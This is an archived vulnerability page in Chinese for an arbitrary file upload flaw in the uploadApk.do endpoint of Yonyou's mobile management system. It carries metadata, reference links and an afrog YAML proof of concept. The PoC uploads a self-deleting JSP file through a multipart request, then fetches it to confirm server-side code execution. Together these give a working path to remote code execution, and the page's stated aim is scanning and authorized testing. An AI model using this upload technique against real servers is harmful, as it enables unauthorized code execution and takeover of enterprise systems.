---
title: 'yonyou-mobile-uploadapk-fileupload: 用友 移动管理系统 uploadApk.do 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友 移动管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-mobile-uploadapk-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/1GwFd9CPHJO79_r9nR2wWWzR8WUTp6JO0pkw3BYvWWN19V-YXelDiZAjleGzEklrFcOLR3QkrG_hs7kOOjWJmJQlu3vV1w_BSHFCP6AzvnFgXQelKzOe6sVVnDQjJeum7vPPgb0iXjjsZTykkYgU
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-uploadApk.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684819.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20uploadApk.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/2978
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://cn-sec.com/archives/2077494.html
- https://www.cnblogs.com/pursue-security/p/17764777.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%A7%BB%E5%8A%A8%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86uploadApk%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2088337.html
- https://github.com/fliggyaa/fscanpoc
---

# yonyou-mobile-uploadapk-fileupload: 用友 移动管理系统 uploadApk.do 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1GwFd9CPHJO79_r9nR2wWWzR8WUTp6JO0pkw3BYvWWN19V-YXelDiZAjleGzEklrFcOLR3QkrG_hs7kOOjWJmJQlu3vV1w_BSHFCP6AzvnFgXQelKzOe6sVVnDQjJeum7vPPgb0iXjjsZTykkYgU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友 移动管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 移动管理系统 uploadApk.do 接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限app="用友-移动系统管理"

## PoC

```yaml
id: yonyou-mobile-uploadapk-fileupload

info:
  name: 用友 移动管理系统 uploadApk.do 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |
    用友 移动管理系统 uploadApk.do 接口存在任意文件上传漏洞，攻击者通过漏洞可以获取服务器权限
    app="用友-移动系统管理"
  reference:
    - https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20uploadApk.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
  tags: yonyou,fileupload
  created: 2023/08/09

set:
  r1: randomLowercase(4)
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /maportal/appmanager/uploadApk.do?pk_obj=
      headers: 
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: "\
          ------WebKitFormBoundary{{rboundary}}\r\n\
          Content-Disposition: form-data; name=\"downloadpath\"; filename=\"{{r1}}.jsp\"\r\n\
          Content-Type: application/msword\r\n\
          \r\n\
          <%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>\r\n\
          \r\n\
          ------WebKitFormBoundary{{rboundary}}--\r\n\
          "
    expression: response.status == 200 && response.body.bcontains(b'"status":') 
  r1:
    request:
      method: GET
      path: /maupload/apk/{{r1}}.jsp
    expression: response.status == 200  && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-mobile-uploadapk-fileupload-用友-移动管理系统-uploadapk-do-任意文件上传.yaml`](../../pocs/2025/2025_yonyou-mobile-uploadapk-fileupload-用友-移动管理系统-uploadapk-do-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-mobile-uploadapk-fileupload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E7%94%A8%E5%8F%8B-%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-uploadApk.do-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684819.html
- https://peiqi.wgpsec.org/wiki/oa/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%20%E7%A7%BB%E5%8A%A8%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%20uploadApk.do%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://stack.chaitin.com/poc/detail/2978
- https://blog.csdn.net/qq_36618918/article/details/135522438
- https://cn-sec.com/archives/2077494.html
- https://www.cnblogs.com/pursue-security/p/17764777.html
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8B%E7%A7%BB%E5%8A%A8%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86uploadApk%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://cn-sec.com/archives/2088337.html
- https://github.com/fliggyaa/fscanpoc
